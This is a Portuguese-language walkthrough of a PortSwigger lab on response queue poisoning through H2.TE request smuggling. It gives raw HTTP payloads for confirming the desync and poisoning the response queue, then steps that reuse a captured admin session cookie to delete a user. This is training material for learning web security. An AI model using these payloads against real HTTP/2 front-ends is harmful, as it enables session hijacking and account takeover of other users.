# Lab 11 — Response queue poisoning via H2.TE request smuggling

**Nível:** Expert  
**URL:** https://portswigger.net/web-security/request-smuggling/advanced/response-queue-poisoning/lab-response-queue-poisoning-via-h2-te-request-smuggling  
**Categoria:** HTTP Request Smuggling

## Objetivo
Usar response queue poisoning via H2.TE para capturar a sessão de um administrador e usar o cookie roubado para deletar `carlos`.

## Vulnerabilidade
**H2.TE com Response Queue Poisoning**: O front-end aceita HTTP/2 e faz downgrade para HTTP/1.1 ao comunicar com o back-end. Ao injetar `transfer-encoding: chunked` em HTTP/2, o back-end processa como chunked. Smugglando uma **requisição completa** (não apenas prefixo), o back-end gera **duas respostas** para o que o front-end pensou ser uma única requisição. A resposta extra fica na fila e é entregue à próxima requisição de qualquer usuário — incluindo o admin.

## Configuração do Burp Suite
- Protocolo: **HTTP/2** no Inspector do Burp (Request attributes)
- Adicione o header `transfer-encoding: chunked` manualmente via Inspector
- O `\r\n\r\n` após o Host na requisição smugglada é **obrigatório** para completá-la

## Passos para resolver
1. Configure o protocolo HTTP/2 no Inspector
2. Adicione `Transfer-Encoding: chunked` como header no Inspector
3. Envie o Passo 1 para confirmar H2.TE (alternância de 404/200)
4. Envie o payload de response queue poisoning (Passo 2)
5. Aguarde ~5 segundos e reenvie qualquer GET
6. Repita até capturar uma resposta `302 Found` com `Set-Cookie: session=...` de outro usuário
7. Use o cookie capturado para acessar `/admin`
8. Delete `carlos`

## Payload HTTP Raw

### Passo 1: Confirmar H2.TE
```
POST / HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Transfer-Encoding: chunked

0

SMUGGLED
```
Se uma em cada duas respostas for 404 → H2.TE confirmado.

### Passo 2: Response Queue Poisoning (payload principal)
```
POST /x HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Transfer-Encoding: chunked

0

GET /x HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net

```
*(O `\r\n\r\n` após o Host é obrigatório — completa a requisição smugglada)*

### Passo 3: Usar sessão roubada para acessar admin
```http
GET /admin HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=ADMIN-SESSION-ROUBADA
```

### Passo 4: Deletar carlos
```http
GET /admin/delete?username=carlos HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=ADMIN-SESSION-ROUBADA
```

## Por que funciona
1. O front-end recebe um único POST HTTP/2 e o converte para HTTP/1.1 com `Transfer-Encoding: chunked`
2. O back-end processa os chunks: chunk `0` termina a primeira requisição; `GET /x HTTP/1.1\r\nHost: ...\r\n\r\n` é uma segunda requisição completa
3. O back-end processa **ambas** e gera duas respostas:
   - Resposta 1: 404 para `POST /x` (sua resposta normal)
   - Resposta 2: 404 para `GET /x` (extra, fica na fila)
4. O front-end recebe Resposta 1 (espera 1 → recebe 1) — correto
5. A **próxima requisição de qualquer usuário** recebe a Resposta 2 da fila (resposta errada)
6. Se um admin faz login neste momento, sua resposta `302 Set-Cookie: session=admin` vai para a fila
7. Sua próxima requisição recebe a resposta do admin

**Dica:** Se ficar recebendo muitas respostas erradas sem capturar admin, envie 10 GETs normais para "drenar" a fila e recomeçar o ataque.
